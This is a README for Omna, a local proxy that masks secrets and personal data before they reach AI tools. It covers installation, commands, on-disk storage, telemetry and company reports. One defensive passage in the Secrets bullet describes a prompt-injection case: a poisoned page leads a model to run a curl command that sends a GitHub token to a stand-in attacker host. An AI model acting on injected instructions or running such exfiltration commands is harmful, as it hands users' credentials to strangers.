# Omna — Mask it. Prove it.

[![Omna Guardians. Join the experiment. January 1 to June 30, 2027. Read the invitation.](https://raw.githubusercontent.com/gaurjin/omna-plugin/main/assets/guardians/guardians-join.png)](https://github.com/gaurjin/omna-plugin/blob/main/GUARDIANS.md)

[![Did you leak something to AI today? Watch the Omna Guardians video on YouTube.](https://raw.githubusercontent.com/gaurjin/omna-plugin/main/docs/images/guardians-video-top.jpg)](https://youtu.be/UbRyM-NfsvM)

> [!IMPORTANT]
> **Omna Guardians: join the experiment.** January 1 to June 30, 2027.
>
> Use Omna, share it, try to break it. There is no assignment, just a blank canvas.
>
> **[Read the invitation](https://github.com/gaurjin/omna-plugin/blob/main/GUARDIANS.md)** · **[Sign up](https://omna.dev/guardians)** · **[Watch the video](https://www.youtube.com/watch?v=UbRyM-NfsvM)**

[![Tests](https://github.com/gaurjin/omna-plugin/actions/workflows/tests.yml/badge.svg)](https://github.com/gaurjin/omna-plugin/actions/workflows/tests.yml)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![PyPI](https://img.shields.io/pypi/v/omna-plugin)](https://pypi.org/project/omna-plugin/)

**The privacy and proof layer for AI — for people and agents.**

Omna hides secrets and personal data on your device before any AI or AI agent sees them —
and gives you the report that proves it to auditors, regulators and clients.

**Watch it work** (more on [YouTube](https://www.youtube.com/@OmnaDev)):

| Omna plugin (3:35) | Omna Chrome extension (2:22) |
|---|---|
| [![Omna plugin: full walkthrough](https://raw.githubusercontent.com/gaurjin/omna-plugin/main/docs/images/watch-plugin.jpg)](https://youtu.be/uoqH8QFYTK0) | [![Omna Chrome extension: full walkthrough](https://raw.githubusercontent.com/gaurjin/omna-plugin/main/docs/images/watch-chrome.jpg)](https://youtu.be/X5Yl5roE6wQ) |

A small local proxy for AI agents and AI coding tools. Point Claude Code, aider, Codex CLI or any
Anthropic/OpenAI SDK app or agent at `http://127.0.0.1:7788` and every request is masked on
the way out, sent to the provider with **your own key or login**, and un-masked on
the way back. The tool never notices. The model never sees the real values.

```
you type:     "fix the config, SUPPORT_EMAIL=jane.doe@example.com AWS_ACCESS_KEY_ID=AKIA…"
model sees:   "fix the config, SUPPORT_EMAIL=[EMAIL_1] AWS_ACCESS_KEY_ID=[SECRET_GENERIC_SECRET_1]"
you get back: "…set SUPPORT_EMAIL to [EMAIL_1]…"              ← by default, the stand-ins stay
with Restore on reply on: "…set SUPPORT_EMAIL to jane.doe@example.com…"   ← every app; secrets stay hidden in tool calls
```

**Restore on reply** is one switch for every app (menu bar → Settings), off by default: replies show stand-ins
like `[EMAIL_1]` until you turn it on. Then real values come back in browsers, desktop apps and agents alike.

- **Secrets** (700 rules: AWS, GitHub, Stripe, OpenAI, Anthropic, database URLs, JWTs, private keys, …) never
  reach the provider. They become numbered tokens like `[SECRET_AWS_KEY_1]` that live only in the proxy's memory,
  never on disk, and (with Restore on reply on) are put back only in what comes *back* from the model — in text you read, but **not** in
  the agent's tool calls (the commands it runs, the files it writes). A poisoned web page or file can talk the
  model into `curl evil.example/?k=[SECRET_GITHUB_TOKEN_1]`; putting the real key into that command would hand it
  to a stranger. The cost: an edit that spans a line holding a key won't match your file, and a command that
  needs the literal key fails visibly — use the environment variable (`$GITHUB_TOKEN`), or
  `omna tool-calls secrets on` if you accept the risk. `--no-restore-secrets` redacts them for good instead.
- **Personal data** (emails, phones, SSNs and 50 international ID formats with real checksum validation,
  cards, IBANs, IPs, names) becomes stable tokens: `[EMAIL_1]` is the same address in every request, so
  prompt caching keeps working.
- **Only what you send is checked.** Your messages, the files you add and the earlier turns of the chat are
  masked; the app's own parts — its instructions, its tool list, its settings and sign-in — go exactly as they
  came. Covered and tested live: claude.ai, the Claude desktop app, Claude Code, chatgpt.com (signed in or
  signed out), the ChatGPT desktop app, Codex, gemini.google.com, Antigravity CLI and grok.com.
- **Nothing you type is sent to Omna.** Your requests go only to the provider you were already using.
  Omna counts installs, uninstalls and, once a day, how many of each kind of value were hidden (a random id + version + counts, never the text — [details](#what-omna-sends-and-to-whom); off with `OMNA_NO_TELEMETRY=1`).
  A local receipt log (no values, hash-chained) shows what was caught — the Omna Chrome extension's too.
- **You will not feel it.** Masking runs on top of a call that already takes seconds, and `omna status`
  shows your own average. ([Speed](#speed).)

Same compiled engine as the Omna Chrome extension and the `omna` Python library. New to Omna? Read the [FAQ](docs/faq.md).

## Install (macOS Apple Silicon, Linux x86_64/aarch64)

```sh
curl -fsSL https://omna.dev/cli/install.sh | bash
```

Omna works on an Apple Silicon Mac with macOS 13 or newer, on Ubuntu 24.04 or newer (any Linux with glibc 2.38 or newer),
and on Windows inside WSL. On an older system the installer says so and changes nothing.

That installs the `omna` command (via [uv](https://docs.astral.sh/uv/)), wires Claude Code, and starts the
proxy.

### Installing without piping to a shell

Piping a script from the internet straight into a shell means running it before you have read it.
If that bothers you — and for a privacy tool it reasonably might — **you never have to do it.**
Every step the installer takes, you can take yourself:

```sh
# 1. Read the script first, if you want to see what the one-liner does.
curl -fsSL https://omna.dev/cli/install.sh -o install.sh && less install.sh

# 2. Or skip it entirely — this is all it really does:
uv tool install --python 3.12 omna-plugin        # or: pipx install omna-plugin
omna init            # Claude Code: ANTHROPIC_BASE_URL in ~/.claude/settings.json + a SessionStart hook
omna start -d        # background proxy on 127.0.0.1:7788
omna status
```

The installer has no privileged step of its own: it installs `uv` if you do not have it, runs the
`uv tool install` above, and calls `omna init`. `omna init` is the only part that asks for `sudo`,
`omna init --details` prints the exact commands before it runs them, and `omna uninstall` reverses all of it.

**To remove Omna, type `omna uninstall` in Terminal. Don't drag "Omna Plugin" to the Trash:** that
removes only the menu-bar icon. If you do drag it, Omna notices the next time Claude Code opens or
the menu bar tries to restart Omna: it puts Claude Code and your other coding tools back to normal
and tells you to run `omna uninstall` to finish (the Mac-wide setting and the certificate need your
password).

### Or with Homebrew

```sh
brew tap gaurjin/omna https://github.com/gaurjin/omna-plugin
brew install --cask omna
```

This installs a single self-contained binary — Python, every dependency and the masking engine
baked in — signed with our Developer ID and notarized by Apple. Two commands rather than one
because the recipe lives in this repo instead of a separate tap; see
[docs/homebrew.md](docs/homebrew.md) for why, and [docs/signing.md](docs/signing.md) for how to
verify the signature yourself.
For a step-by-step check of a Homebrew install, see [docs/homebrew-verify.md](docs/homebrew-verify.md).

To remove Omna, run `omna uninstall` — never `brew uninstall` first: Homebrew cannot undo Omna's Mac proxy setting,
certificate and Claude Code settings, and `omna uninstall` does, then removes the program itself (it asks Homebrew for you). It also deletes the record file and
the key of the hidden-values list. One Keychain item stays on purpose: the record chain's key and last
link, so a reinstall continues the same chain.

`omna init` also wires **aider**, **Codex CLI**, **VS Code** (Copilot Chat and similar chat
extensions), and **Continue** automatically if each is already installed/configured — nothing is
added for a tool you don't have. Wire one later, or a tool you didn't have yet: `omna enable aider`
/ `codex` / `continue`; `omna disable` reverts it. Is aider set to your own address for Claude (a
company gateway)? Keep it in `~/.env`: Omna hides private details first, then sends on to that
address. VS Code is Mac-only for now (`omna init`'s Mac
step); see [omna.dev/help/plugin-supported-tools](https://omna.dev/help/plugin-supported-tools) for
the full list, including the tools that only offer an in-app setting (Cline, Windsurf — one
line, typed once, inside the tool) and the ones not supported yet, with the real reason why.

On a Mac, `omna init` also does one more thing: it trusts a local certificate ("Omna Local
Certificate Authority") and points the system proxy at Omna via a PAC file that names only AI
hostnames, so apps that don't use `ANTHROPIC_BASE_URL`/`OPENAI_BASE_URL` (a desktop chat app, a
browser) are masked too — not just Claude Code. That's one `sudo` password prompt, printed before
it runs. Pass `--no-system` to skip it and wire Claude Code only. `omna uninstall` reverts it.

On a Mac, `omna init` also starts a menu-bar icon (`omna menubar`). Click it for today's three counts
(Fields masked, Uploads protected, Sent as-is — the same words as the Omna Chrome extension), a Recent list, the
on/off switch (pause for 15 minutes, 1 hour, or until you resume), Settings (File uploads, Restore on
reply, Launch at login, Never hide, Always mask) and Export Proof Report (today, 7 or 30 days, as PDF, CSV or JSON,
saved where you choose). **A pause switches masking off:** Omna keeps running but masks nothing, so
browsers, desktop apps and coding tools go to the AI unmasked (an open Claude Code chat keeps working). The icon shows a red dot,
and a timed pause ends by itself. Nothing is masked or recorded while paused; only the pause itself is written (when it began, when it ended and how long it lasted; the report lists every pause in a "Protection was off" table),
so `omna report` shows how long protection was off.
The icon is the only thing Omna adds to System Settings → Login
Items: the masking proxy has no login item of its own, the menu-bar process supervises it.
Quitting the icon only stops that one process: relaunch it any time from Spotlight/Launchpad as
**Omna Plugin** (a small `.app` at `/Applications/Omna Plugin.app`), or turn on its **Launch at Login** toggle so it comes back on its own
after every reboot or log-out. Its **Keep Local Reports** toggle turns the receipt log off entirely
(not just hides it) for anyone who doesn't want even anonymous counts kept on their machine —
`omna status`/`omna report`/`omna log` still run, they just have nothing new to show while it's off.

Cline and Windsurf only offer an in-app setting (paste `http://127.0.0.1:7788` / `/v1` — see the docs
link above for the exact menu path). Any custom SDK app uses the same address, by hand:

```sh
export ANTHROPIC_BASE_URL=http://127.0.0.1:7788   # Anthropic SDK
export OPENAI_BASE_URL=http://127.0.0.1:7788/v1   # OpenAI SDK
```

Grok Build (formerly Cursor) is not covered yet: its chats go to its own servers, not
through this computer, so Omna cannot see them.

## What is covered

| Surface | How | Turn it off |
|---|---|---|
| Claude Code, aider, Codex CLI, VS Code, Continue | wired automatically by `omna init` (each only if already installed) | `omna disable claude-code` / `aider` / `codex` / `continue` |
| Cline, Windsurf | one in-app setting, typed once — [full instructions](https://omna.dev/help/plugin-supported-tools) | unset it in the tool |
| Custom SDK apps | `ANTHROPIC_BASE_URL`/`OPENAI_BASE_URL` set by hand | unset the env var |
| Browsers (claude.ai, chatgpt.com, gemini, … — a named list, not every site; add your own with `omna hosts add SITE`) | the system proxy (PAC + a local certificate), set up by `omna init` on a Mac | `omna hosts remove SITE` for one site, `omna init --no-system` or `omna uninstall` for all of them |
| Desktop AI apps that honour the system proxy | same system proxy as browsers | same as above |
| Desktop apps that ignore the system proxy | `omna capture app NAME` (per app, through its own signed network extension) | `omna bypass app NAME` (stops masking; there's no command yet to release the app from capture itself) |
| Any specific app, at any layer | `omna bypass app NAME` — tunnelled through untouched, no record | `omna mask app NAME` |

**What fast masking finds, on every message:** 700 kinds of secrets (API keys, tokens, passwords),
emails, phone numbers, card and bank numbers (checksums checked), government IDs from many countries
— including India: Aadhaar, PAN, GSTIN, Voter ID, passport, driving licence, UPI IDs, vehicle
numbers, ABHA, UAN and PIN codes — and a first name with a surname written together, from public
name lists (US and Indian names). Smart masking adds names and addresses written as ordinary
sentences. Any category except secrets can be switched off with `omna categories`.

On a chat website, Omna masks what **you** send (your messages, pastes and files). The site's own
security checks (Cloudflare's robot check, ChatGPT's anti-abuse check) and its own usage and error
reports are forwarded byte-for-byte and get no record (only what you send does). Editing them got people signed out of claude.ai, so Omna never does.

**Attached files** are masked inside and stay the same kind of file: text, `.env` and code files,
Word `.docx`, Excel `.xlsx` / `.xlsb` / `.xls`, LibreOffice `.odt` / `.ods` and `.rtf` (only the text changes;
formatting, styles and images are kept). **On a Mac**, pictures and screenshots have each line
holding a value blacked out, and PDFs have each page holding a value turned into a picture with
black boxes (the text layer under it is removed; clean pages and clean PDFs are left untouched).
Old Word `.doc`, Excel 95 and older `.xls`, PowerPoint, and — on Linux — pictures and PDFs go as they are, and
`omna log` says `NOT masked: ...`. Every size limit, and what happens above it, is listed in
[Where masking stops](#where-masking-stops).

It makes no difference how a file or text gets into the chat box — the + button, drag and drop,
or a paste (some sites turn a long paste into a file) — and Perplexity's uploads to its own Amazon
storage are covered too. A value Omna finds once is masked everywhere it appears in that message.

## Try it in 30 seconds

```sh
omna mask "email jane.doe@example.com, key AKIAIOSFODNN7EXAMPLE, phone 212-555-0199"
# email [EMAIL_1], key [SECRET_AWS_KEY_1], phone [PHONE_1]

omna mask --realistic "email jane.doe@example.com, key AKIAIOSFODNN7EXAMPLE, phone 212-555-0199"
# email robert.jones@example.org, key [SECRET_AWS_KEY_N], phone 415-555-0128
#  ...the key stays a label on purpose. See "Two masking styles" below.

omna log         # one line per request: time, app, where it went, what was hidden (and "NOT masked: ..." for anything Omna could not read)
omna log --verify
```
For a simple prompt-level before-and-after example, see
[Before and After: Masking Example](docs/masking-before-after.md).

## Commands

| Command | What it does |
|---|---|
| `omna start [-d] [--no-restore-secrets \| --restore-secrets]` | Run the proxy (foreground, or `-d` in the background). Smart masking follows `omna smart` (off by default). `--no-restore-secrets` is saved: it stays on after a restart until you pass `--restore-secrets`. |
| `omna tool-calls [secrets\|personal] [on\|off]` | What goes back into an agent's tool calls — the commands it runs and the files it writes. Secrets: **off** by default (a poisoned page cannot get your key sent anywhere); personal data: on. Read live, no restart. |
| `omna smart [on\|off]` | Smart masking: on-device models that also catch names and addresses written in sentences. **Off by default.** Encouraged for work about people (legal, health, HR, clients); for coding, leave it off — fast masking still hides 700 kinds of secrets and 10 categories of personal IDs like emails, phone numbers, card and bank numbers and government IDs. Turn it on: `omna smart on`. With no argument, says which it is. |
| `omna privacy-filter [on\|off]` | Toggle the optional second smart-masking model (OpenAI privacy filter, **off by default**, requires 16 GB RAM and `omna smart on` to run). With no argument, shows whether it is on or off. |
| `omna categories [on\|off NAME...]` | What Omna masks. `omna categories off PHONE` lets phone numbers through; `on` undoes it. Categories: `PERSON EMAIL PHONE ADDRESS GOV_ID FINANCIAL HEALTH EMPLOYMENT DIGITAL BIRTH`. **Secrets (API keys, passwords, tokens) are always masked and cannot be switched off.** |
| `omna stop` / `omna ensure` | Stop the background proxy / start it if it is not running (the Claude Code hook calls this). |
| `omna help` / `omna help all` | The commands most people need, in plain words / every command by topic. |
| `omna status [--details]` | Is Omna on, and what is protected? Today's numbers. `--details`: everything, for when something is wrong. |
| `omna menubar` | Mac status icon (starts automatically): today's counts, Recent, pause/resume, Settings (**File uploads**, **Restore on reply** — one switch for every app, off by default — Launch at login, **Never hide** and **Always mask** — your two word lists) and Export Proof Report. Settings take effect on the next request — no restart. |
| `omna log [-n 20] [--since YYYY-MM-DD] [--until YYYY-MM-DD] [--verify] [--json]` | Local receipts. Filter by date with `--since` / `--until` (inclusive). `--verify` checks the hash chain (e.g., `omna log --verify` → `OK: 3 receipts, chain intact`). |
| `omna report [--days 7] [--json] [--html FILE]` | Weekly summary from the receipts: requests enabled, secrets hidden, personal data masked, destinations, chain status, masking speed. |
| `omna report --export FILE` | Write a **counts-only** copy of that report, safe to hand to a company admin — numbers plus your org/department tags. No prompt text, no real values, no usernames, no file paths, no app names. |
| `omna report --merge FILE...` | Add up exported files into one company view plus a per-department view. A machine whose file is collected twice is counted once. |
| `omna enroll [--org NAME] [--dept NAME] [--forget]` | Tag this machine so its exports can be grouped. With no arguments, shows the current tags. Nothing is sent anywhere — see below. |
| `omna enroll --key KEY …` | Join your company, from the install line your Omna admin gives you. The company sees counts and the names of the AI apps used, never text; `omna enroll` shows exactly what, and what it decides. `omna enroll --forget` leaves. |
| `omna mask [--smart] [--counts] [--explain] [--realistic] [TEXT or -]` | Mask a string or stdin. `--smart` turns on smart masking for that call, `--counts` also says how many of each kind were hidden, `--explain` prints what was hidden and why something was not, and `--realistic` uses realistic made-up values instead of numbered tokens. |
| `omna style [tokens\|realistic]` | How a masked value is written: a numbered token (the default, every door) or a realistic fake value (your browser only — refused for anything that writes files). Prints what changed and which doors it affects. |
| `omna allow VALUE` | **Never hide**: leave this exact word or value visible from now on (a false alarm). Same list as Never hide in the menu bar and the Omna Chrome extension. Worked example: [docs/allow-false-positive.md](docs/allow-false-positive.md). |
| `omna mask-always VALUE [--label NAME]` | Always mask this value (a client or project name). The stand-in uses the label: `--label CLIENT` gives `[CLIENT_1]` (default `CLIENT`; capital letters and `_` only). `VALUE` needs at least 2 characters. The same word is never on both lists: your latest choice wins, and Omna says it moved the word. |
| `omna tls [strict\|default\|pin HOST\|unpin HOST]` | How Omna verifies the AI provider on the way out. With no argument it shows the current mode and pinned hosts. `strict` checks providers against the certifi bundle instead of this machine's trust store. `pin HOST` shows the live keys; add `--save` to store them (a pinned host stops working if its certificate rotates). |
| `omna version` | Print the plugin and engine versions. |
| `omna forget` | Wipe the token registry and its encryption key (personal-data tokens renumber; a secret's stand-in number is never reused, even after this). |
| `omna crash [--show N] [--send] [--issue] [--always\|--never] [--clear]` | What broke on this machine. Masked by Omna's own engine before it is written to disk, and **sent to omna.dev only if you say so**: `--send` sends the pending reports now, `--always` sends them from now on (`--never` stops it), or you answer yes to the one question asked after a crash. `--issue` opens a GitHub issue pre-filled with the report instead, and you submit it or close the tab. |
| `omna verify-model` | Re-hash both on-device smart models and compare every file to the hash this engine was built against. Does the full check every time, never a cached answer. |
| `omna dashboard` | Open the live dashboard. It is protected by a local token (`~/.omna/dashboard.token`, owner-only), so another program on your machine cannot read your numbers over HTTP. The token is never part of the address the browser keeps: it rides after a `#` once, then in a header. |
| `omna receipts` | Open the Receipts page: one line for each message you sent, with what was hidden and where it came from. Never a real value. Same token as the dashboard. |
| `omna mappings` | Open the Mappings Review screen — every value Omna has masked, real values hidden until you click Reveal. Same token as the dashboard. |
| `omna init [--project] [--no-system]` / `omna uninstall` | Wire / un-wire Claude Code, aider, Codex CLI, VS Code and Continue (each only if already installed), and (on a Mac, unless `--no-system`) the system proxy + certificate. `init` backs up every settings file it touches first and removes only its own keys on uninstall. `uninstall` also stops the proxy and deletes `~/.omna` (settings, the hidden-values list, the record file and the smart masking models), the list's key, and the leftovers older versions made outside it (`~/Library/Caches/omna`, `~/Library/Application Support/Omna`, `~/Library/Caches/dev.omna.plugin.app`) on every platform — the record chain's key stays in the Keychain so a reinstall continues the chain; the program itself is removed as the last step. |
| `omna tools` / `omna enable TOOL` / `omna disable TOOL` | Show, or turn on/off, which tools Omna covers. `enable`/`disable claude-code`, `aider`, `codex`, or `continue` also wire/unwire it (same as `init`/`uninstall`); other tool names (Cursor) just record the policy today. |
| `omna apps` / `omna bypass app NAME` / `omna mask app NAME` | Show, or set, what happens to an app's traffic through the system proxy: `mask` (default) tokenises it like everything else, `bypass` tunnels it through untouched (no record: nothing was checked). |
| `omna capture app NAME` | Also check an app that ignores the system proxy, through its own signed network extension. Undo it with `--off`. |
| `omna hosts` / `omna hosts add HOST` / `omna hosts remove HOST` | Show, or add/remove, the hostnames the system proxy treats as AI traffic. Step by step: [docs/custom-ai-hosts.md](docs/custom-ai-hosts.md). |

```text
$ omna status

  Omna is on.

  ✓ Your whole Mac is protected
      (AI apps, AI websites in your browsers, and coding tools)

  ✓ The Omna Chrome extension is connected
      It also masks inside the chat box, before you press Send.

  Today
      3 messages went to AI
      12 private details were hidden
      Proof: 3 records on this Mac, none changed ✓

  ✓ Fast masking is ON
      Hides secrets and personal IDs before any AI sees them.

  ...

  Only the masked message goes to the AI you already use.
  Your content never reaches Omna.

  More detail:  omna status --details
```

## Speed

Fast masking (rules + checksums) runs on top of an AI call that already takes seconds: you will not feel it.
Smart masking (off by default, `omna smart on`) adds on-device models, which take longer; the opt-in OpenAI
privacy filter (`omna privacy-filter on`, 16 GB machines) takes longest on long messages
(see [Smart masking](#smart-masking-off-by-default-models-chosen-for-you)).

`omna report` shows the real average for **your** machine and your traffic, so you never have to take our word for it.

The proxy relays the stream as it arrives (pings included), forwards `anthropic-beta`, `anthropic-version`,
`cache_control` and the `system` array untouched, and forwards provider errors unmodified, per Claude Code's
[gateway compatibility guide](https://code.claude.com/docs/en/llm-gateway-protocol).

## What is stored on your machine

| File (`~/.omna/`) | Contents | Permissions |
|---|---|---|
| `registry.json` | token → real value for reversible PII (needed to restore replies), for this session only: it is deleted when you quit Omna, uninstall or reinstall it, or restart your Mac. Secrets are never in it; they live in the running proxy's memory only. For each secret it keeps only its stand-in **number** against a keyed fingerprint (never the secret), so the same secret gets the same stand-in after a restart. | 0600 + **encrypted** |
| `receipts.jsonl`, then one `receipts-YYYY-MM.jsonl` each month | one hash-chained record per request: route, status, ms, and what was found (kind, layer, what was done, a keyed fingerprint of each value). No values. The Omna Chrome extension's records join the same chain while the curl command runs, so `omna report` covers both. | 0600 + **encrypted** |
| `fingerprint.key` | only on a machine without a Keychain: the secret that keys the value fingerprints (on a Mac it comes from the Keychain). | 0600 |
| `models/` | the smart masking models (`kiji-pii`, `privacy-filter`). Everything Omna makes lives in this one folder; a copy left in `~/Library/Caches/omna` by an older version is moved here once, never downloaded again. | |
| `ruleset.json` | your two lists — **Never hide** (`allowlist`, `omna allow`) and **Always mask** (`custom_rules`, `omna mask-always`) — (`{"allowlist": [...], "custom_rules": [{"label": "CUSTOMER_ID", "pattern": "ACME-\\d{6}"}]}`). Created with loopback addresses (`127.0.0.1`, `0.0.0.0`, `::1`, `localhost`) allowlisted. An allowlist **pattern** never spares a secret (only an entry naming one exact value does, e.g. via `omna allow`), and a pattern that matches everything (`.+`) is refused and named in `omna status`. The file's fingerprint is on every receipt, so a change to what is not masked shows in `omna report`. | 0600 |
| `secret_counters.json` | the highest stand-in number given to each kind of secret — numbers only, so a number never comes to mean a second secret, even after a restart or `omna forget`. | 0600 |
| `paused.json` | only while masking is paused or stopped on purpose: since when, and when the pause ends by itself. | 0600 |
| `proxy.log`, `omna.pid` | background-process housekeeping | |
| `policy.json` | which tools/apps/hosts are covered, and — only if you ran `omna enroll` — an organisation name, a department name, and a random device id. | 0600 |
| `company.json` | only if this computer joined a company with `omna enroll --key`: the company's name and rules, this computer's own signing key and access token. | 0600 |
| `ruleset-start.json` | only if your own list file cannot be read: the lists every install starts with, used until you fix yours. | 0600 |
| `ruleset-company.json` | only then: your two lists plus the company's words, as the masking engine reads them. After leaving, the company's words are taken out. | 0600 |
| `crashes.jsonl` | the last 50 crashes: error type, message, stack frames (filenames only), versions. Masked by the engine before it is written, so a value that leaked into an error message is a token here too. Sent to omna.dev only if you say so (`omna crash`). | 0600 |
| `dashboard.token` | the local secret the dashboard asks for. | 0600 |
| `install_id` | a random id made on the first `omna init`, so the uninstall and daily counts match the install count. Nothing else. | 0600 |
| `usage_sent.json` | which days' counts were already sent (a short fingerprint per day), so a day is not sent twice. | |

### Glossary

- **Allowlist:** A list of exact values that are never masked. An allowlist pattern never spares a secret — only an entry naming one exact value does (for example via `omna allow`) — and an allowed value is still written to the receipts.
- **Fingerprint:** A short label Omna makes from something bigger (a value it masked, or your ruleset.json file) so it can tell whether it has seen that exact thing before without keeping the thing itself. The same secret gets the same fingerprint in every request, record and scan, which is how omna report counts different values without storing any of them; the label is keyed to your computer, so it differs on someone else's. Example: the made-up secret sk-fake-example-key always gets the fingerprint 9f2c1a04b7de6538, and changing one character changes the fingerprint.
- **Receipt:** One line in `receipts.jsonl` recording a single request after the fact — its route, status, how long it took, and what was found (kind, layer, what was done, a keyed fingerprint of each value) — never the value itself. Chained to the receipt before it, so an entry can't be quietly edited or removed without `omna report` noticing.
- **Redaction:** Removing a value for good. A redacted value is never put back in the model's reply, unlike tokenising, where Omna swaps a value for a token such as `[EMAIL_1]` and restores the real value in replies.
- **Registry:** The token → real value lookup kept in `registry.json`, only for the current session, so a masked reply can be unmasked back to you. Secrets are never in it; deleted when you quit Omna, uninstall or reinstall it, or restart your Mac.
- **Ruleset:** Your `ruleset.json` — the **allowlist** (never hide) and **custom rules** (always mask) that decide what Omna masks for you. Its fingerprint is on every receipt, so a change to it shows up in `omna report`.
- **Token:** The stand-in Omna writes in place of a masked value — for example `[EMAIL_1]` — so the same real value always gets the same token in one session. Swapped back for the real value when the reply comes in, which is what makes it different from redaction, above.

### Sample rulesets

| Sample | Best for | Masked | Passed through (`mask_off` / `allowlist`) |
|---|---|---|---|
| [`examples/ruleset-fintech-strict.json`](examples/ruleset-fintech-strict.json) | Fintech teams, client data, production setups | Secrets, bare `sk-` keys, all PII (`PERSON`, `EMAIL`, `PHONE`, `ADDRESS`, `GOV_ID`, `FINANCIAL`, `HEALTH`, `EMPLOYMENT`, `DIGITAL`, `BIRTH`), bank accounts, IFSC, IPv6, loopback | None (empty `allowlist` and `mask_off`) |
| [`examples/ruleset-healthcare-strict.json`](examples/ruleset-healthcare-strict.json) | Healthcare teams handling patient data (a starting point, not medical or legal advice) | Secrets, built-in PII, plus labelled patient names, birth dates, addresses and postcodes, phone and fax numbers, record, patient and member numbers. Names in ordinary sentences need smart masking, and some can still be missed | None (empty `allowlist` and `mask_off`) |
| [`examples/ruleset-support.json`](examples/ruleset-support.json) | Support teams pasting customer messages into AI tools | Secrets, built-in PII (names, emails, phones, addresses, cards, keys), plus names written behind a support label and labelled or street addresses | Ticket IDs in the invented shape `TKT-000123`, kept visible by one `allowlist` entry; nothing switched off |
| [`examples/ruleset-solo-relaxed.json`](examples/ruleset-solo-relaxed.json) | Solo developers on personal/local projects (**do not copy into team or production setups**) | Secrets (API keys, tokens, passwords), bare `sk-` keys, `FINANCIAL` (cards/bank/IBAN/UPI), `GOV_ID`, `HEALTH`, `EMPLOYMENT` | `PERSON`, `EMAIL`, `PHONE`, `ADDRESS`, `DIGITAL`, `BIRTH`, plus `127.0.0.1`, `::1`, `localhost`, `*@example.com` |

### What Omna sends, and to whom

Your requests go to one place: the AI provider you were already using, with your own key.

To us, small counts, the same ones the Omna Chrome extension sends, to `https://omna.dev/api/public/telemetry`:

- one on the first `omna init` and one on `omna uninstall`:
  `{"device_id": <random id from ~/.omna/install_id>, "event": "install" or "uninstall", "version", "source": "cli"}`;
- while Omna runs, at most once an hour, one per day you used it:
  `{..., "event": "daily_active", "day": "2026-11-21", "counts": {"EMAIL": 5, "API_KEY": 1}}` —
  how many of each kind were masked that day, added up from your local receipts.

No prompts, no values, no hosts, app names, username, hostname or file path. Your computer type
(Mac or Linux) is in the request's user-agent. The code is one short file,
`src/omna_plugin/installping.py`. Turn it all off with `OMNA_NO_TELEMETRY=1` or `DO_NOT_TRACK=1`.

Only if this computer joined a company (`omna enroll --key`), to Omna's company service: the computer's
name, system, Omna version, team, a random id and a public key when it joins; a question for new rules
every 5 minutes; and once an hour how many of each kind were hidden, how many messages were blocked, how
often Omna was paused or stopped and which rules version it uses, signed by this computer. Also once an hour: which
AI apps were used, by name (like ChatGPT in Chrome), and how many messages each one got; how many uploads Omna
checked; how many things went out as they were and why (like a PDF Omna could not read); and how long Omna was
off. A program Omna does not know is only called "an app on this Mac". Never text, values, file names or web
addresses. A label you made up yourself is sent as `CUSTOM`. The two settings above do not turn
this off; `omna enroll --forget` does. The code is `src/omna_plugin/company.py`.

Once a day, and for each report you save from the menu bar, Omna sends one 32-byte code and a random number to DigiCert's public
time-stamping service (`http://timestamp.digicert.com`), which signs the code with the date. The code is made
from the records' own codes or from the report file, so a record or report changed later no longer matches its
stamp. Nothing about you, your messages or your computer is sent, no id and no version. The code is
`src/omna_plugin/stamp.py`; the same two settings turn it off.

Once a day Omna also reads the newest version number from the install script of the latest release
on GitHub (the file the install line itself downloads), so `omna status` and the menu bar can say
"Update available". It only reads: nothing about you or your computer is sent. The code is `src/omna_plugin/updatecheck.py`;
the same two settings turn it off.

Crash reports, only if you say so, to `https://omna.dev/api/public/crash`: the masked rows from
`~/.omna/crashes.jsonl`, exactly as they sit on disk. They go only when you run `omna crash --send`,
turn on `omna crash --always`, or answer yes to the one-time question Omna asks after a crash.
`omna crash` shows you the exact bytes first, and sending never deletes your local copy.
`omna crash --issue` opens a pre-filled GitHub issue instead, that **you** submit, or close.
The code is one short file, `src/omna_plugin/crashsend.py`.

There is no licence check and no update ping.

### Where the real values live, and what protects them

`registry.json` is the only file Omna writes that contains real values, so it is
the only one that needs more than file permissions.

It is sealed with **AES-256-GCM**. The key is 32 random bytes kept in your
**macOS Keychain** — never on disk next to the file it opens, and never sent
anywhere. GCM also authenticates, so a file that someone edited fails to open
instead of quietly handing back changed mappings.

- `omna status` always tells you which state you are in, in plain words.
- If your machine has no Keychain (Linux, CI, a headless box), the registry
  stays as it was before: plaintext at `0600`. Omna says so loudly rather than
  refusing to run — and on that kind of machine, turn on full-disk encryption.
  A worked Linux example: [docs/linux-no-keychain.md](docs/linux-no-keychain.md).
- `OMNA_REGISTRY_ENCRYPTION=off` opts out entirely and touches the Keychain not
  at all.
- If the key is ever lost, Omna keeps masking but stops writing, so it can never
  overwrite mappings it cannot read. `omna forget` starts cleanly from scratch.
- `omna forget` and `omna uninstall` remove the key along with the file. (The record chain's own
  key is a separate Keychain item and stays, so a reinstall continues the same chain.)

## Company reports, without a server

A company with 100 laptops does not want 100 separate reports, and Omna does not
want their prompts. So the rollup is done with files, not a backend. Step by step, with
example output: [Read your first Omna report](docs/report.md).

1. IT tags each machine at install time (or later with `omna enroll`):
   `curl -fsSL https://omna.dev/cli/install.sh | bash -s -- --org "Acme Inc" --dept engineering`
2. Each machine writes a counts-only file: `omna report --export machine.json`
3. Whoever is collecting them runs `omna report --merge *.json` and gets a
   company total plus a per-department breakdown.

**Nothing is uploaded.** There is no Omna server in this picture at all — the
files move however that company already moves files. The export is an
allowlist of number fields, so a new field added to the report later cannot
quietly start riding along. It deliberately leaves out your home path (which
carries your username) and which apps you run. The device id is random and
local; it exists so two files can be told apart and a duplicate can be spotted,
and `omna enroll --forget` deletes it.

## Two masking styles: numbered tokens, or realistic fake values

Omna can write a masked value in one of two ways. **Numbered tokens are the
default, everywhere**, and most people never need to change it.

| | what the AI receives | when it suits |
|---|---|---|
| **tokens** (default) | `email [EMAIL_N]` | anything that writes files, and anywhere you want a mistake to be obvious |
| **realistic** | `email robert.jones@example.org` | chat and prose, where ordinary-looking text gets you a better answer |

```sh
omna style              # what is in force, door by door
omna style realistic    # switch on realistic values (browser only — see below)
omna style tokens       # back to the default

omna mask --realistic "email jane.doe@acme.com, key AKIAIOSFODNN7EXAMPLE"
# email michael.jones63@example.org, key [SECRET_AWS_KEY_N]
```

### Why both exist, and why the realistic style is refused for coding tools

